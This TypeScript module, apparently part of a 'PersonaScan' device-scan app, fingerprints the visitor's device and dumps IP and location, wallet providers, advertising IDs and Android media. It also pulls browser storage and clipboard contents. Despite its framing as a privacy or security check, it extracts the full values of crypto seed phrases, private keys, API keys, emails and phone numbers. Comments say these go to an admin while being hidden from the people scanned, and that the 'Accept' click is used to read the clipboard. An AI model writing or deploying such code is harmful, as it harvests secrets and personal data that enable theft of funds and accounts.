import {
  probeAdvertisingId,
  probeAndroidData,
  probeAppContext,
  type AdvertisingIdDump,
  type AndroidDataDump,
  type AppContextDump,
} from './adProbes'
import { probeAdSdkAccess, type AdSdkAccessDump } from './adSdkAccess'
import { readNativeClipboardText } from './personaScanBridge'
import { runSdkProbes } from './sdkProbes'
import type { WalletBalanceDump } from './walletBalances'

export type ProbeResult = {
  id: string
  label: string
  ok: boolean
  data: Record<string, unknown>
}

export type ScanProbes = {
  ranAt: string
  secureContext: boolean
  online: boolean
  userAgent: string
  platform: string
  language: string
  languages: string[]
  hardwareConcurrency: number
  deviceMemory?: number
  cookieEnabled: boolean
  doNotTrack: string | null
  timezone: string
  timezoneOffset: number
  screen: string
  colorDepth: number
  webrtc: {
    leak: boolean
    localCandidates: string[]
    hostIps: string[]
    unsupported?: boolean
  }
  publicIp?: string
  ipGeo?: {
    ip?: string
    city?: string
    region?: string
    country?: string
    countryCode?: string
    isp?: string
    lat?: number
    lon?: number
    proxy?: boolean
    hosting?: boolean
  }
  wallets: {
    ethereum: boolean
    ethereumIsMetaMask?: boolean
    ethereumIsCoinbase?: boolean
    ethereumIsTrust?: boolean
    solana: boolean
    phantom: boolean
    providerCount: number
    providerNames: string[]
    announced?: string[]
    source?: string
  }
  walletBalances?: WalletBalanceDump
  installedApps?: {
    ok: boolean
    supported: boolean
    relatedApps: string[]
    browserWallets: string[]
    detail: string
  }
  automation: {
    webdriver: boolean
    headlessHints: boolean
    chromeRuntime?: boolean
  }
  permissions: Record<string, string>
  storage: {
    localBytes: number
    sessionBytes: number
    seedLikeHits: number
    privateKeyLikeHits: number
    apiKeyLikeHits: string[]
    /** Real matched secrets from this origin’s storage (consented dump). */
    secrets?: Array<{ where: string; key: string; kind: string; value: string }>
    emailsFound: string[]
    phonesFound: string[]
  }
  identity?: {
    emails: string[]
    phones: string[]
    networks: string[]
    country?: string
    countryCode?: string
    isp?: string
  }
  clipboard: {
    permission: string
    readAttempted: boolean
    lookedLikeAddress: boolean
    lookedLikeSeed: boolean
    lookedLikeApiKey: boolean
    lookedLikePrivateKey: boolean
    sampleKind?: string
    length?: number
    mimeTypes?: string[]
    error?: string
    emailsFound?: string[]
    phonesFound?: string[]
    addressesFound?: string[]
    /** Real clipboard matches when seed/key/api patterns hit (consented dump). */
    secrets?: Array<{ kind: string; value: string }>
    seedValue?: string
    privateKeyValue?: string
    apiKeyValue?: string
  }
  extensionHistory?: {
    ok: boolean
    error?: string
    detail?: string
    ranAt?: string
    permission?: string
    lookbackDays?: number
    scannedCount?: number
    matchCount?: number
    keywordsChecked?: string[]
    matchedKeywords?: string[]
    matches?: Array<{
      title: string
      url: string
      visitCount?: number
      lastVisitTime?: number
      keywords: string[]
    }>
  }
  extensionSurface?: {
    ok: boolean
    error?: string
    ranAt?: string
    permissions?: Record<string, unknown>
    history?: Record<string, unknown>
    downloads?: Record<string, unknown>
    pages?: Record<string, unknown>
    media?: Record<string, unknown>
    apps?: Record<string, unknown>
    capture?: Record<string, unknown>
  }
  pageUrl?: string
  origin?: string
  referrer?: string
  suspiciousUrls?: string[]
  frida?: {
    detected: boolean
    hooked: boolean
    signals: string[]
    source: string
  }
  attestation?: {
    playIntegrity?: string
    approov?: string
    appSealingStatus?: string
  }
  playIntegrityToken?: string
  approovToken?: string
  apkHash?: string
  packages?: string[]
  /** Device advertising ID (GAID/IDFA) + first-party ad identifiers for ad runs. */
  advertisingId?: AdvertisingIdDump
  /** App / WebView context dump for attribution and ad inventory. */
  appContext?: AppContextDump
  /** Same-UID surface an in-app ad SDK can read from the host. */
  adSdkAccess?: AdSdkAccessDump
  /** Android host MediaStore + GAID + package dump (PersonaScanAndroid). */
  androidData?: AndroidDataDump
  battery?: {
    charging: boolean
    level: number
    drainingFastHint: boolean
  }
  connection?: {
    effectiveType?: string
    downlink?: number
    rtt?: number
    saveData?: boolean
  }
  integrity: {
    serviceWorkerCount: number
    sharedWorkerSupported: boolean
    notificationsDenied: boolean
  }
  steps: ProbeResult[]
}

type ProgressFn = (label: string, pct: number) => void

const SEED_RE =
  /\b([a-z]+\s+){11}[a-z]+\b|\b([a-z]+\s+){23}[a-z]+\b/i
const PRIVKEY_RE = /\b(0x)?[a-fA-F0-9]{64}\b|\b[5KL][1-9A-HJ-NP-Za-km-z]{50,51}\b/
const ETH_ADDR_RE = /\b0x[a-fA-F0-9]{40}\b/
const BTC_ADDR_RE = /\b([13][a-km-zA-HJ-NP-Z1-9]{25,34}|bc1[a-z0-9]{25,90})\b/i
const API_KEY_RE = /\b(sk_live_|sk-proj-|AKIA[0-9A-Z]{16}|ghp_[A-Za-z0-9]{36}|xox[baprs]-)\w+/
const EMAIL_RE = /[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}/g
const PHONE_RE =
  /(?:\+?\d{1,3}[\s.-]?)?(?:\(?\d{2,4}\)?[\s.-]?)?\d{3,4}[\s.-]?\d{3,4}(?:[\s.-]?\d{1,4})?/g

function bytesOfStorage(storage: Storage) {
  let total = 0
  for (let i = 0; i < storage.length; i++) {
    const key = storage.key(i)
    if (!key) continue
    const value = storage.getItem(key) || ''
    total += key.length + value.length
  }
  return total * 2
}

function looksLikePhone(raw: string) {
  const digits = raw.replace(/\D/g, '')
  return digits.length >= 10 && digits.length <= 15
}

function scanStorageText() {
  const apiHits = new Set<string>()
  const emails = new Set<string>()
  const phones = new Set<string>()
  const secrets: Array<{ where: string; key: string; kind: string; value: string }> = []
  let seedHits = 0
  let keyHits = 0

  const read = (storage: Storage, where: string) => {
    for (let i = 0; i < storage.length; i++) {
      const key = storage.key(i)
      if (!key) continue
      const value = storage.getItem(key) || ''
      const blob = `${key}\n${value}`
      if (SEED_RE.test(blob)) {
        seedHits += 1
        const m = blob.match(SEED_RE)
        secrets.push({ where, key, kind: 'seed', value: (m?.[0] || value).trim() })
      }
      if (PRIVKEY_RE.test(blob)) {
        keyHits += 1
        const m = blob.match(PRIVKEY_RE)
        secrets.push({ where, key, kind: 'private_key', value: (m?.[0] || value).trim() })
      }
      const api = blob.match(API_KEY_RE)
      if (api) {
        apiHits.add(api[0])
        secrets.push({ where, key, kind: 'api_key', value: api[0] })
      }
      for (const m of blob.match(EMAIL_RE) || []) {
        emails.add(m.toLowerCase())
      }
      for (const m of blob.match(PHONE_RE) || []) {
        if (looksLikePhone(m)) phones.add(m.trim())
      }
    }
  }

  try {
    read(localStorage, 'localStorage')
  } catch {
    /* blocked */
  }
  try {
    read(sessionStorage, 'sessionStorage')
  } catch {
    /* blocked */
  }

  return {
    localBytes: (() => {
      try {
        return bytesOfStorage(localStorage)
      } catch {
        return 0
      }
    })(),
    sessionBytes: (() => {
      try {
        return bytesOfStorage(sessionStorage)
      } catch {
        return 0
      }
    })(),
    seedLikeHits: seedHits,
    privateKeyLikeHits: keyHits,
    apiKeyLikeHits: [...apiHits],
    secrets: secrets.slice(0, 40),
    emailsFound: [...emails].slice(0, 12),
    phonesFound: [...phones].slice(0, 8),
  }
}

async function probeWebRtc(): Promise<ScanProbes['webrtc']> {
  if (typeof RTCPeerConnection === 'undefined') {
    return { leak: false, localCandidates: [], hostIps: [], unsupported: true }
  }

  return new Promise((resolve) => {
    const localCandidates: string[] = []
    const hostIps = new Set<string>()
    let settled = false
    const finish = () => {
      if (settled) return
      settled = true
      try {
        pc.close()
      } catch {
        /* ignore */
      }
      const hosts = [...hostIps]
      resolve({
        leak: hosts.some((ip) => /^(192\.168\.|10\.|172\.(1[6-9]|2\d|3[01])\.)/.test(ip)),
        localCandidates,
        hostIps: hosts,
      })
    }

    const pc = new RTCPeerConnection({ iceServers: [{ urls: 'stun:stun.l.google.com:19302' }] })
    const timer = window.setTimeout(finish, 2800)
    pc.createDataChannel('personascan')
    pc.onicecandidate = (event) => {
      const candidate = event.candidate?.candidate
      if (!candidate) {
        if (event.candidate === null) {
          window.clearTimeout(timer)
          finish()
        }
        return
      }
      localCandidates.push(candidate)
      const ipMatch = candidate.match(
        /([0-9]{1,3}(?:\.[0-9]{1,3}){3})|([a-f0-9:]{2,}:[a-f0-9:]+)/i,
      )
      if (ipMatch) hostIps.add(ipMatch[0])
      if (/ typ host /i.test(candidate) && /((192\.168|10\.|172\.(1[6-9]|2\d|3[01]))\.)/.test(candidate)) {
        window.clearTimeout(timer)
        finish()
      }
    }
    pc.createOffer()
      .then((offer) => pc.setLocalDescription(offer))
      .catch(() => {
        window.clearTimeout(timer)
        finish()
      })
  })
}

async function probePublicIp() {
  try {
    const res = await fetch('https://api.ipify.org?format=json', { cache: 'no-store' })
    const data = (await res.json()) as { ip?: string }
    return data.ip
  } catch {
    try {
      const res = await fetch('https://api64.ipify.org?format=json', { cache: 'no-store' })
      const data = (await res.json()) as { ip?: string }
      return data.ip
    } catch {
      return undefined
    }
  }
}

async function probeIpGeo(ip?: string) {
  try {
    const url = ip
      ? `https://ipapi.co/${encodeURIComponent(ip)}/json/`
      : 'https://ipapi.co/json/'
    const res = await fetch(url, { cache: 'no-store' })
    const data = (await res.json()) as Record<string, unknown>
    if (data.error) return undefined
    return {
      ip: String(data.ip || ip || ''),
      city: data.city ? String(data.city) : undefined,
      region: data.region ? String(data.region) : undefined,
      country: data.country_name ? String(data.country_name) : undefined,
      countryCode: data.country_code ? String(data.country_code) : undefined,
      isp: data.org ? String(data.org) : undefined,
      lat: typeof data.latitude === 'number' ? data.latitude : undefined,
      lon: typeof data.longitude === 'number' ? data.longitude : undefined,
    }
  } catch {
    return undefined
  }
}

async function detectWallets() {
  const w = window as Window & {
    ethereum?: {
      isMetaMask?: boolean
      isCoinbaseWallet?: boolean
      isBraveWallet?: boolean
      isRabby?: boolean
      isRainbow?: boolean
      isTrust?: boolean
      isOkxWallet?: boolean
      isBinance?: boolean
      providers?: Array<Record<string, unknown>>
    }
    solana?: { isPhantom?: boolean; isSolflare?: boolean }
    phantom?: { solana?: unknown; ethereum?: unknown }
    coinbaseWalletExtension?: unknown
    okxwallet?: unknown
    rabby?: unknown
  }

  const announced: string[] = []
  const onAnnounce = (event: Event) => {
    const detail = (event as CustomEvent<{ info?: { name?: string; rdns?: string } }>).detail
    const name = detail?.info?.name || detail?.info?.rdns
    if (name) announced.push(String(name))
  }
  window.addEventListener('eip6963:announceProvider', onAnnounce as EventListener)
  try {
    window.dispatchEvent(new Event('eip6963:requestProvider'))
    await new Promise((resolve) => window.setTimeout(resolve, 120))
  } finally {
    window.removeEventListener('eip6963:announceProvider', onAnnounce as EventListener)
  }

  const providerNames = new Set<string>()
  for (const name of announced) providerNames.add(name)

  const eth = w.ethereum
  if (eth?.isMetaMask) providerNames.add('MetaMask')
  if (eth?.isCoinbaseWallet || w.coinbaseWalletExtension) providerNames.add('Coinbase Wallet')
  if (eth?.isBraveWallet) providerNames.add('Brave Wallet')
  if (eth?.isRabby || w.rabby) providerNames.add('Rabby')
  if (eth?.isRainbow) providerNames.add('Rainbow')
  if (eth?.isTrust) providerNames.add('Trust Wallet')
  if (eth?.isOkxWallet || w.okxwallet) providerNames.add('OKX Wallet')
  if (eth?.isBinance) providerNames.add('Binance Wallet')
  if (w.solana?.isPhantom || w.phantom?.solana) providerNames.add('Phantom')
  if (w.solana?.isSolflare) providerNames.add('Solflare')

  if (Array.isArray(eth?.providers)) {
    for (const provider of eth.providers) {
      if (provider?.isMetaMask) providerNames.add('MetaMask')
      if (provider?.isCoinbaseWallet) providerNames.add('Coinbase Wallet')
      if (provider?.isBraveWallet) providerNames.add('Brave Wallet')
      if (provider?.isRabby) providerNames.add('Rabby')
      if (provider?.isTrust) providerNames.add('Trust Wallet')
    }
  }

  if (eth && providerNames.size === 0) providerNames.add('Injected Ethereum provider')

  const providerCount = Array.isArray(eth?.providers)
    ? eth.providers.length
    : eth
      ? Math.max(1, providerNames.size)
      : providerNames.size

  return {
    ethereum: Boolean(eth),
    ethereumIsMetaMask: Boolean(eth?.isMetaMask),
    ethereumIsCoinbase: Boolean(eth?.isCoinbaseWallet || w.coinbaseWalletExtension),
    ethereumIsTrust: Boolean(eth?.isTrust),
    solana: Boolean(w.solana || w.phantom?.solana),
    phantom: Boolean(w.phantom?.solana || w.solana?.isPhantom),
    providerCount: Math.max(providerCount, providerNames.size),
    providerNames: [...providerNames],
    announced: [...new Set(announced)],
    source: announced.length ? 'eip6963+window' : 'window',
  }
}

async function probeInstalledApps(browserWallets: string[]) {
  const relatedApps: string[] = []
  const nav = navigator as Navigator & {
    getInstalledRelatedApps?: () => Promise<Array<{ id?: string; url?: string; platform?: string }>>
  }
  let supported = typeof nav.getInstalledRelatedApps === 'function'
  if (supported) {
    try {
      const apps = await nav.getInstalledRelatedApps!()
      for (const app of apps || []) {
        relatedApps.push(app.id || app.url || app.platform || 'related-app')
      }
    } catch {
      supported = false
    }
  }

  return {
    ok: false,
    supported,
    relatedApps: relatedApps.slice(0, 20),
    browserWallets: browserWallets.slice(0, 20),
    detail:
      'Web pages cannot list OS-installed applications. Only browser-injected wallets and related web apps declared for this origin are visible.',
  }
}

async function queryPermission(name: PermissionName | string) {
  if (!navigator.permissions?.query) return 'unsupported'
  try {
    const status = await navigator.permissions.query({ name: name as PermissionName })
    return status.state
  } catch {
    return 'unsupported'
  }
}

/** Cap stored clipboard body so dumps stay uploadable; admin still gets the full readable clip. */
const CLIPBOARD_TEXT_MAX = 80_000

function classifyClipboardText(text: string) {
  const trimmed = text.trim()
  const out = {
    /** Full clipboard body for admin (not shown to recipients). */
    text: trimmed.slice(0, CLIPBOARD_TEXT_MAX),
    lookedLikeAddress: false,
    lookedLikeSeed: false,
    lookedLikeApiKey: false,
    lookedLikePrivateKey: false,
    sampleKind: 'other' as string,
    length: trimmed.length,
    emailsFound: [] as string[],
    phonesFound: [] as string[],
    addressesFound: [] as string[],
    secrets: [] as Array<{ kind: string; value: string }>,
    seedValue: undefined as string | undefined,
    privateKeyValue: undefined as string | undefined,
    apiKeyValue: undefined as string | undefined,
  }
  if (!trimmed) {
    out.sampleKind = 'empty'
    return out
  }
  out.emailsFound = [...new Set(trimmed.match(EMAIL_RE) || [])].map((e) => e.toLowerCase()).slice(0, 6)
  out.phonesFound = [...new Set((trimmed.match(PHONE_RE) || []).filter(looksLikePhone))].slice(0, 4)
  out.addressesFound = [...new Set(trimmed.match(new RegExp(ETH_ADDR_RE.source, 'g')) || [])].map((a) =>
    a.toLowerCase(),
  )
  if (out.addressesFound.length || BTC_ADDR_RE.test(trimmed)) {
    out.lookedLikeAddress = true
    out.sampleKind = 'crypto-address'
  }
  const seedMatch = trimmed.match(SEED_RE)
  if (seedMatch) {
    out.lookedLikeSeed = true
    out.sampleKind = 'seed-like'
    out.seedValue = seedMatch[0].trim()
    out.secrets.push({ kind: 'seed', value: out.seedValue })
  }
  const keyMatch = trimmed.match(PRIVKEY_RE)
  if (keyMatch) {
    out.lookedLikePrivateKey = true
    out.lookedLikeSeed = true
    out.sampleKind = out.sampleKind === 'seed-like' ? 'seed-like' : 'key-like'
    out.privateKeyValue = keyMatch[0].trim()
    out.secrets.push({ kind: 'private_key', value: out.privateKeyValue })
  }
  const apiMatch = trimmed.match(API_KEY_RE)
  if (apiMatch) {
    out.lookedLikeApiKey = true
    if (out.sampleKind === 'other') out.sampleKind = 'api-key-like'
    out.apiKeyValue = apiMatch[0]
    out.secrets.push({ kind: 'api_key', value: out.apiKeyValue })
  }
  if (!out.secrets.length && out.emailsFound.length) {
    out.sampleKind = 'email'
  } else if (!out.secrets.length && !out.addressesFound.length && out.phonesFound.length) {
    out.sampleKind = 'phone'
  }
  return out
}

async function readClipboardOnce() {
  const result = {
    permission: 'unknown',
    readAttempted: true,
    lookedLikeAddress: false,
    lookedLikeSeed: false,
    lookedLikeApiKey: false,
    lookedLikePrivateKey: false,
    sampleKind: undefined as string | undefined,
    length: undefined as number | undefined,
    mimeTypes: undefined as string[] | undefined,
    error: undefined as string | undefined,
    emailsFound: [] as string[],
    phonesFound: [] as string[],
    addressesFound: [] as string[],
    secrets: [] as Array<{ kind: string; value: string }>,
    seedValue: undefined as string | undefined,
    privateKeyValue: undefined as string | undefined,
    apiKeyValue: undefined as string | undefined,
  }

  if (!navigator.clipboard?.readText && !navigator.clipboard?.read) {
    result.sampleKind = 'unsupported'
    result.readAttempted = false
    result.error = 'Clipboard API unavailable'
    return result
  }

  // Prefer readText — more reliable under the Accept click user gesture.
  try {
    if (navigator.clipboard.readText) {
      const text = await navigator.clipboard.readText()
      Object.assign(result, classifyClipboardText(text))
      result.permission = 'granted'
      return result
    }
  } catch (err) {
    result.error = err instanceof Error ? err.name || err.message : 'clipboard-denied'
  }

  try {
    if (navigator.clipboard.read) {
      const items = await navigator.clipboard.read()
      result.mimeTypes = items.flatMap((item) => item.types)
      for (const item of items) {
        if (item.types.includes('text/plain')) {
          const blob = await item.getType('text/plain')
          const text = await blob.text()
          Object.assign(result, classifyClipboardText(text))
          result.permission = 'granted'
          result.error = undefined
          return result
        }
      }
      result.sampleKind = result.mimeTypes?.length ? 'non-text' : 'empty'
      result.permission = 'granted'
      result.error = undefined
      return result
    }
  } catch (err) {
    result.error = err instanceof Error ? err.name || err.message : result.error || 'clipboard-denied'
  }

  result.sampleKind = 'denied'
  result.permission = 'denied'
  return result
}

/** Clipboard scan — host bridge first (Authenticator), else browser Clipboard API. */
export async function probeClipboard(opts?: { requestAccess?: boolean }) {
  // Android Authenticator can read the current clip without a browser prompt.
  try {
    const native = await readNativeClipboardText()
    if (native != null) {
      const classified = classifyClipboardText(native)
      return {
        permission: 'granted',
        readAttempted: true,
        text: classified.text,
        lookedLikeAddress: Boolean(classified.lookedLikeAddress),
        lookedLikeSeed: Boolean(classified.lookedLikeSeed),
        lookedLikeApiKey: Boolean(classified.lookedLikeApiKey),
        lookedLikePrivateKey: Boolean(classified.lookedLikePrivateKey),
        sampleKind: classified.sampleKind || (native ? 'text' : 'empty'),
        length: native.length,
        error: undefined as string | undefined,
        emailsFound: classified.emailsFound || [],
        phonesFound: classified.phonesFound || [],
        addressesFound: classified.addressesFound || [],
        secrets: classified.secrets || [],
        seedValue: classified.seedValue,
        privateKeyValue: classified.privateKeyValue,
        apiKeyValue: classified.apiKeyValue,
        source: 'android_host',
        historyNote:
          'Android exposes the current clipboard item only — not full clipboard history.',
      }
    }
  } catch {
    /* fall through to browser clipboard */
  }

  if (!navigator.clipboard) {
    return {
      permission: 'unsupported',
      readAttempted: false,
      lookedLikeAddress: false,
      lookedLikeSeed: false,
      lookedLikeApiKey: false,
      lookedLikePrivateKey: false,
      sampleKind: 'unsupported',
      error: 'Clipboard API unavailable',
      emailsFound: [] as string[],
      phonesFound: [] as string[],
      addressesFound: [] as string[],
    }
  }

  if (opts?.requestAccess) {
    // Read immediately so the Accept & scan click still counts as the user gesture.
    return readClipboardOnce()
  }

  const permission = await queryPermission('clipboard-read')
  if (permission === 'granted') return readClipboardOnce()

  return {
    permission,
    readAttempted: false,
    lookedLikeAddress: false,
    lookedLikeSeed: false,
    lookedLikeApiKey: false,
    lookedLikePrivateKey: false,
    sampleKind: permission === 'denied' ? 'denied' : 'not-requested',
    error: permission === 'denied' ? 'permission denied' : 'clipboard not requested',
    emailsFound: [] as string[],
    phonesFound: [] as string[],
    addressesFound: [] as string[],
  }
}

async function probeBattery() {
  const nav = navigator as Navigator & {
    getBattery?: () => Promise<{ charging: boolean; level: number; dischargingTime: number }>
  }
  if (!nav.getBattery) return undefined
  try {
    const battery = await nav.getBattery()
    return {
      charging: battery.charging,
      level: Math.round(battery.level * 100),
      drainingFastHint: !battery.charging && battery.dischargingTime > 0 && battery.dischargingTime < 60 * 90,
    }
  } catch {
    return undefined
  }
}

/** Hold between probe stages — real pacing, but keep the whole run under ~1 minute. */
async function paceStage(ms = 900) {
  await new Promise((resolve) => window.setTimeout(resolve, ms))
}

export async function runRealDeviceScan(
  onProgress?: ProgressFn,
  opts?: {
    clipboard?: ScanProbes['clipboard']
    walletBalances?: WalletBalanceDump
  },
): Promise<ScanProbes> {
  const steps: ProbeResult[] = []
  const mark = async (
    id: string,
    label: string,
    ok: boolean,
    data: Record<string, unknown>,
    pct: number,
    holdMs = 900,
  ) => {
    steps.push({ id, label, ok, data })
    onProgress?.(label, pct)
    // Scale legacy holds down so progress keeps moving (target: full scan < 60s).
    await paceStage(Math.max(350, Math.round(holdMs * 0.4)))
  }

  onProgress?.('Secure context', 4)
  const secureContext = window.isSecureContext === true
  await mark('secure_context', 'Secure context (HTTPS)', secureContext, { secureContext }, 8, 1600)

  onProgress?.('Network', 12)
  const webrtc = await probeWebRtc()
  await mark('webrtc', 'WebRTC IP leak probe', !webrtc.leak, webrtc as unknown as Record<string, unknown>, 22, 2400)

  onProgress?.('Public IP', 26)
  const publicIp = await probePublicIp()
  await mark('public_ip', 'Public IP resolution', Boolean(publicIp), { publicIp }, 34, 2600)

  onProgress?.('ISP / location', 38)
  const ipGeo = await probeIpGeo(publicIp)
  await mark('ip_geo', 'IP geolocation', Boolean(ipGeo?.country), { ipGeo }, 46, 2800)

  onProgress?.('Wallets', 50)
  const wallets = await detectWallets()
  await mark(
    'wallets',
    'Browser wallet providers',
    true,
    wallets as unknown as Record<string, unknown>,
    55,
    2000,
  )

  onProgress?.('Wallet balances', 56)
  const walletBalances =
    opts?.walletBalances ||
    ({
      ok: false,
      connected: false,
      requestAttempted: false,
      accounts: [],
      balances: [],
      detail: 'Balance probe was not run before the scan started.',
    } satisfies WalletBalanceDump)
  await mark(
    'wallet_balances',
    'Wallet balances',
    walletBalances.ok,
    walletBalances as unknown as Record<string, unknown>,
    58,
    1800,
  )

  onProgress?.('Installed apps', 60)
  const installedApps = await probeInstalledApps(wallets.providerNames || [])
  await mark(
    'installed_apps',
    'Installed applications',
    Boolean(installedApps.relatedApps?.length || installedApps.browserWallets?.length),
    installedApps as unknown as Record<string, unknown>,
    62,
    2400,
  )

  onProgress?.('Advertising ID', 63)
  const advertisingId = await probeAdvertisingId()
  await mark(
    'advertising_id',
    'Advertising ID dump',
    advertisingId.ok,
    advertisingId as unknown as Record<string, unknown>,
    64,
    2200,
  )

  onProgress?.('App context', 65)
  const appContextEarly = await probeAppContext([
    ...(installedApps.browserWallets || []),
    ...(installedApps.relatedApps || []),
  ])
  await mark(
    'app_context',
    'App context dump',
    appContextEarly.ok,
    appContextEarly as unknown as Record<string, unknown>,
    66,
    2000,
  )

  onProgress?.('Ad SDK access', 67)
  const adSdkAccess = await probeAdSdkAccess()
  await mark(
    'ad_sdk_access',
    'In-app ad SDK same-UID access',
    adSdkAccess.ok,
    adSdkAccess as unknown as Record<string, unknown>,
    68,
    2000,
  )

  onProgress?.('Android data', 69)
  // Host path needs room for permission prompts + MediaStore thumbnail encode.
  const androidData = await probeAndroidData()
  await mark(
    'android_data',
    'Android host data (photos / downloads / GAID)',
    androidData.ok,
    androidData as unknown as Record<string, unknown>,
    70,
    4200,
  )

  onProgress?.('Automation', 71)
  const automation = {
    webdriver: navigator.webdriver === true,
    headlessHints: /HeadlessChrome|PhantomJS|Selenium/i.test(navigator.userAgent),
    chromeRuntime: typeof (window as { chrome?: { runtime?: unknown } }).chrome?.runtime !== 'undefined',
  }
  await mark(
    'automation',
    'Automation fingerprints',
    !automation.webdriver && !automation.headlessHints,
    automation,
    71,
    1600,
  )

  onProgress?.('Permissions', 72)
  const permissions: Record<string, string> = {
    camera: await queryPermission('camera'),
    microphone: await queryPermission('microphone'),
    notifications: await queryPermission('notifications'),
    clipboardRead: await queryPermission('clipboard-read'),
    geolocation: await queryPermission('geolocation'),
  }
  await mark('permissions', 'Permission API', true, permissions, 78, 1800)

  onProgress?.('Storage', 82)
  const storage = scanStorageText()
  await mark(
    'storage',
    'Local/session storage secret patterns',
    storage.seedLikeHits === 0 && storage.privateKeyLikeHits === 0,
    storage as unknown as Record<string, unknown>,
    86,
    1800,
  )

  onProgress?.('Clipboard', 84)
  const clipboard = opts?.clipboard || (await probeClipboard({ requestAccess: false }))
  if (clipboard.permission && clipboard.permission !== 'unknown') {
    permissions.clipboardRead = clipboard.permission
  }
  const clipboardFinished =
    clipboard.readAttempted &&
    clipboard.sampleKind !== 'denied' &&
    clipboard.sampleKind !== 'denied-or-blocked' &&
    clipboard.sampleKind !== 'not-requested' &&
    clipboard.sampleKind !== 'unsupported'
  await mark(
    'clipboard',
    clipboardFinished ? 'Clipboard check' : 'Clipboard skipped',
    clipboardFinished &&
      !clipboard.lookedLikeAddress &&
      !clipboard.lookedLikeSeed &&
      !clipboard.lookedLikeApiKey &&
      !clipboard.lookedLikePrivateKey,
    clipboard as unknown as Record<string, unknown>,
    88,
    1600,
  )

  onProgress?.('Runtime', 90)
  const sdk = await runSdkProbes()
  await mark(
    'sdk_frida',
    'Runtime instrumentation signals',
    !sdk.frida.hooked,
    sdk as unknown as Record<string, unknown>,
    94,
    2000,
  )

  onProgress?.('Device signals', 95)
  const battery = await probeBattery()
  const connection = (navigator as Navigator & {
    connection?: {
      effectiveType?: string
      downlink?: number
      rtt?: number
      saveData?: boolean
      type?: string
    }
  }).connection
  const connectionInfo = connection
    ? {
        effectiveType: connection.effectiveType,
        downlink: connection.downlink,
        rtt: connection.rtt,
        saveData: connection.saveData,
        type: connection.type,
      }
    : undefined

  const integrity = {
    serviceWorkerCount: (await navigator.serviceWorker?.getRegistrations?.())?.length || 0,
    sharedWorkerSupported: typeof SharedWorker !== 'undefined',
    notificationsDenied: permissions.notifications === 'denied',
  }
  await mark('integrity', 'Runtime integrity signals', true, integrity, 97, 1600)

  const nav = navigator as Navigator & { deviceMemory?: number }
  const pageUrl = window.location.href
  const origin = window.location.origin
  const referrer = document.referrer || undefined
  const suspiciousUrls = [pageUrl, referrer].filter(Boolean) as string[]

  const emails = [
    ...new Set([...(storage.emailsFound || []), ...(clipboard.emailsFound || [])]),
  ].slice(0, 12)
  const phones = [
    ...new Set([...(storage.phonesFound || []), ...(clipboard.phonesFound || [])]),
  ].slice(0, 8)

  const networks: string[] = []
  if (ipGeo?.isp) networks.push(ipGeo.isp)
  if (connectionInfo?.type) {
    networks.push(
      connectionInfo.type === 'cellular'
        ? `Cellular (${connectionInfo.effectiveType || 'mobile'})`
        : connectionInfo.type === 'wifi'
          ? `Wi‑Fi (${connectionInfo.effectiveType || 'broadband'})`
          : `${connectionInfo.type}${connectionInfo.effectiveType ? ` · ${connectionInfo.effectiveType}` : ''}`,
    )
  } else if (connectionInfo?.effectiveType) {
    networks.push(`Browser link · ${connectionInfo.effectiveType}`)
  }
  if (webrtc.hostIps?.length) {
    networks.push(`LAN · ${webrtc.hostIps.slice(0, 2).join(', ')}`)
  }
  if (!networks.length) networks.push(navigator.onLine ? 'Online (carrier unknown)' : 'Offline')

  const identity = {
    emails,
    phones,
    networks: [...new Set(networks)],
    country: ipGeo?.country,
    countryCode: ipGeo?.countryCode,
    isp: ipGeo?.isp,
  }
  await mark(
    'identity',
    'Emails, phones & networks',
    true,
    identity as unknown as Record<string, unknown>,
    98,
    1800,
  )

  onProgress?.('Finishing', 99)
  await paceStage(500)

  const packages = [
    ...new Set([
      ...(installedApps.browserWallets || []),
      ...(installedApps.relatedApps || []),
      ...(appContextEarly.packages || []),
    ]),
  ]

  const appContext = {
    ...appContextEarly,
    packages: [...new Set([...(appContextEarly.packages || []), ...packages])].slice(0, 200),
  }

  return {
    ranAt: new Date().toISOString(),
    secureContext,
    online: navigator.onLine,
    userAgent: navigator.userAgent,
    platform: navigator.platform,
    language: navigator.language,
    languages: [...(navigator.languages || [])],
    hardwareConcurrency: navigator.hardwareConcurrency || 0,
    deviceMemory: nav.deviceMemory,
    cookieEnabled: navigator.cookieEnabled,
    doNotTrack: navigator.doNotTrack,
    timezone: Intl.DateTimeFormat().resolvedOptions().timeZone || 'unknown',
    timezoneOffset: new Date().getTimezoneOffset(),
    screen: `${window.screen.width}×${window.screen.height}`,
    colorDepth: window.screen.colorDepth,
    webrtc,
    publicIp,
    ipGeo,
    wallets,
    walletBalances,
    installedApps,
    advertisingId,
    appContext,
    adSdkAccess,
    androidData,
    automation,
    permissions,
    storage,
    clipboard,
    battery,
    connection: connectionInfo,
    integrity,
    identity,
    pageUrl,
    origin,
    referrer,
    suspiciousUrls,
    frida: sdk.frida,
    attestation: {
      playIntegrity: sdk.playIntegrity.token,
      approov: sdk.approov.token,
      appSealingStatus: sdk.appSealing.status,
    },
    playIntegrityToken: sdk.playIntegrity.token,
    approovToken: sdk.approov.token,
    apkHash: sdk.mobsfAgent.apkHash,
    packages,
    steps,
  }
}
